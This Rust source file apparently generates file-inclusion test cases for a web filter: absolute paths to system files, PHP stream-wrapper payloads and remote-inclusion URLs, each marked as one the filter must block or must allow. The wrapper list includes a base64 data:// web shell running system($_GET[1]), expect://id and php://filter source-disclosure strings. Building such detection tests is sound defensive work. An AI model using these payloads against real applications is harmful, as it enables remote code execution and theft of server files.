//! Inclusion without a climb: absolute paths to files no list names, PHP's stream
//! wrappers, and remote inclusion (a URL in a parameter an application includes a file
//! from), each built from its grammar.

use crate::climbs::Reach;
use crate::climbs::{EXTS, Ext, UNIX_ROOTS, WINDOWS_ROOTS, target};
use crate::harness::{Loc, PARAMS, Rng};

/// How an absolute path is written.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Prefix {
    /// `/etc/…`
    Slash,
    /// `c:\windows\…`, `C:/Windows/…`
    Drive,
    /// `file:///etc/…`
    FileUrl,
    /// `\\localhost\c$\windows\…`
    Unc,
}

#[derive(Clone, Debug)]
pub(crate) struct Absolute {
    pub(crate) prefix: Prefix,
    pub(crate) root: &'static str,
    pub(crate) ext: Ext,
    pub(crate) nul: bool,
    pub(crate) loc: Loc,
    pub(crate) target: String,
}

impl Absolute {
    pub(crate) fn payload(&self) -> String {
        let t = self.target.replace(' ', "%20");
        let mut out = match self.prefix {
            Prefix::Slash => format!("/{t}"),
            Prefix::Drive => format!("c:\\{}", t.replace('/', "\\")),
            Prefix::FileUrl => format!("file:///{t}"),
            Prefix::Unc => format!("\\\\localhost\\c$\\{}", t.replace('/', "\\")),
        };
        if self.nul {
            out.push_str("%00");
        }
        out
    }

    /// A file URL, a share's path, or a NUL: no form sends these. A path from a root
    /// directory alone is measured.
    pub(crate) fn must_block(&self) -> bool {
        matches!(self.prefix, Prefix::FileUrl | Prefix::Unc) || self.nul
    }
}

pub(crate) fn absolutes(n: usize, listed: impl Fn(&str) -> bool) -> Vec<Absolute> {
    let mut r = Rng(0xD1B5_4A32_D192_ED03);
    let mut out = Vec::with_capacity(n);
    while out.len() < n {
        let prefix = r.pick(&[Prefix::Slash, Prefix::Drive, Prefix::FileUrl, Prefix::Unc]);
        let windows = matches!(prefix, Prefix::Drive | Prefix::Unc);
        let (reach, root) = if windows {
            (Reach::WindowsRoot, r.pick(&WINDOWS_ROOTS))
        } else {
            (Reach::UnixRoot, r.pick(&UNIX_ROOTS))
        };
        let ext = r.pick(&EXTS);
        let target = target(&mut r, reach, root, ext);
        if listed(&target) {
            continue;
        }
        out.push(Absolute {
            prefix,
            root,
            ext,
            nul: r.below(4) == 0,
            loc: r.pick(&PARAMS),
            target,
        });
    }
    out
}

/// A PHP stream wrapper that `include` and `fopen` accept, as an attacker writes it.
pub(crate) const WRAPPERS: &[(&str, &str)] = &[
    (
        "filter_b64",
        "php://filter/convert.base64-encode/resource={t}",
    ),
    (
        "filter_rot13",
        "php://filter/read=string.rot13/resource={t}",
    ),
    ("filter_short", "php://filter/resource={t}"),
    (
        "filter_upper",
        "PHP://FILTER/convert.base64-encode/resource={t}",
    ),
    ("input", "php://input"),
    (
        "data_b64",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWzFdKTsgPz4=",
    ),
    ("data_plain", "data://text/plain,<?php phpinfo(); ?>"),
    (
        "data_noslash",
        "data:text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWzFdKTsgPz4=",
    ),
    ("expect", "expect://id"),
    ("phar", "phar://uploads/{n}.jpg/{t}"),
    ("zip", "zip://uploads/{n}.jpg%23{t}"),
    ("zlib", "compress.zlib://{t}"),
    ("glob", "glob://{n}/*"),
    ("file_unix", "file:///etc/{n}.conf"),
    ("file_windows", "file:///c:/windows/{n}.ini"),
];

/// How a wrapper's scheme is written.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum WrapEnc {
    Plain,
    /// `php%3a%2f%2f`
    Pct,
    /// `php%253a%252f%252f`
    Double,
}

pub(crate) fn wrapper(r: &mut Rng, template: &str, enc: WrapEnc) -> String {
    let t = format!("{}.php", r.name());
    let v = template.replace("{t}", &t).replace("{n}", &r.name());
    match enc {
        WrapEnc::Plain => v,
        WrapEnc::Pct => v.replacen("://", "%3a%2f%2f", 1).replacen(':', "%3a", 1),
        WrapEnc::Double => v.replacen("://", "%253a%252f%252f", 1),
    }
}

/// Where the included URL points.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Host {
    /// `vexqor.com`
    Name,
    /// `203.0.113.7`
    Ip,
    /// `vexqor.com:8080`
    NamePort,
    /// `user@vexqor.com`
    User,
}

/// The file the URL names.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum RemoteFile {
    /// `/vexqor.txt`: code served as text, so the remote server doesn't run it
    Text,
    /// `/vexqor.php`
    Script,
    /// `/vexqor.jpg`: code in an image
    Image,
    /// `/vexqor`
    Bare,
    /// `/`
    Root,
    /// `/vexqor/lunmip.html`
    Page,
}

/// What follows the URL: what cuts off the extension the application appends.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Cut {
    None,
    /// `?`
    Question,
    /// `??`
    Questions,
    /// `?vexqor=`
    EmptyParam,
    /// `%00`
    Nul,
    /// `%23`
    Hash,
}

/// Parameters PHP applications include a file from.
pub(crate) const FILE_PARAMS: [&str; 16] = [
    "file", "page", "include", "inc", "path", "template", "document", "module", "view", "load",
    "lang", "dir", "conf", "style", "layout", "content",
];

/// Parameters that carry a URL to fetch or go to.
pub(crate) const URL_PARAMS: [&str; 8] = [
    "url", "redirect", "next", "return", "link", "src", "callback", "image",
];

#[derive(Clone, Debug)]
pub(crate) struct Remote {
    pub(crate) scheme: &'static str,
    pub(crate) host: Host,
    pub(crate) file: RemoteFile,
    pub(crate) cut: Cut,
    pub(crate) param: &'static str,
    pub(crate) file_param: bool,
    pub(crate) loc: Loc,
    pub(crate) payload: String,
}

impl Remote {
    /// A file parameter given a URL to a raw address, or with an empty query, fragment
    /// or a NUL that cuts off a forced extension; any parameter given a URL to a raw
    /// address that ends in a script or text file, or cut by a NUL. Measured, not
    /// required: a URL that ends in `?` in other parameters (analytics send the current
    /// page so, `dl=https://host/?`, hundreds of times in the development half of
    /// legitimate traffic) and an empty last parameter (`?x=`), with which a search
    /// form's URL ends (`page=https://host/search?q=&sort=` in an error report).
    pub(crate) fn must_block(&self) -> bool {
        let cut = matches!(
            self.cut,
            Cut::Question | Cut::Questions | Cut::Hash | Cut::Nul
        );
        let ip = self.host == Host::Ip;
        let code = matches!(self.file, RemoteFile::Text | RemoteFile::Script);
        (self.file_param && (cut || ip)) || (ip && code) || self.cut == Cut::Nul
    }

    /// An ordinary link in any parameter: a named host, a page, an image or nothing,
    /// nothing cut off. It must not block.
    pub(crate) fn link(&self) -> bool {
        self.host != Host::Ip
            && matches!(
                self.file,
                RemoteFile::Page | RemoteFile::Root | RemoteFile::Image | RemoteFile::Bare
            )
            && self.cut == Cut::None
    }
}

pub(crate) fn remotes(n: usize) -> Vec<Remote> {
    let mut r = Rng(0x94D0_49BB_1331_11EB);
    (0..n)
        .map(|_| {
            let scheme = r.pick(&["http", "https", "ftp"]);
            let host = r.pick(&[Host::Name, Host::Ip, Host::NamePort, Host::User]);
            let file = r.pick(&[
                RemoteFile::Text,
                RemoteFile::Script,
                RemoteFile::Image,
                RemoteFile::Bare,
                RemoteFile::Root,
                RemoteFile::Page,
            ]);
            let cut = r.pick(&[
                Cut::None,
                Cut::Question,
                Cut::Questions,
                Cut::EmptyParam,
                Cut::Nul,
                Cut::Hash,
            ]);
            let file_param = r.below(2) == 0;
            let param = if file_param {
                r.pick(&FILE_PARAMS)
            } else {
                r.pick(&URL_PARAMS)
            };
            let name = r.name();
            let authority = match host {
                Host::Name => format!("{name}.com"),
                Host::Ip => "203.0.113.7".to_string(),
                Host::NamePort => format!("{name}.com:8080"),
                Host::User => format!("user@{name}.com"),
            };
            let stem = r.name();
            let path = match file {
                RemoteFile::Text => format!("/{stem}.txt"),
                RemoteFile::Script => format!("/{stem}.php"),
                RemoteFile::Image => format!("/{stem}.jpg"),
                RemoteFile::Bare => format!("/{stem}"),
                RemoteFile::Root => "/".to_string(),
                RemoteFile::Page => format!("/{stem}/{}.html", r.name()),
            };
            let cut_s = match cut {
                Cut::None => String::new(),
                Cut::Question => "?".to_string(),
                Cut::Questions => "??".to_string(),
                Cut::EmptyParam => format!("?{}=", r.name()),
                Cut::Nul => "%00".to_string(),
                Cut::Hash => "%23".to_string(),
            };
            Remote {
                scheme,
                host,
                file,
                cut,
                param,
                file_param,
                loc: r.pick(&PARAMS),
                payload: format!("{scheme}://{authority}{path}{cut_s}"),
            }
        })
        .collect()
}
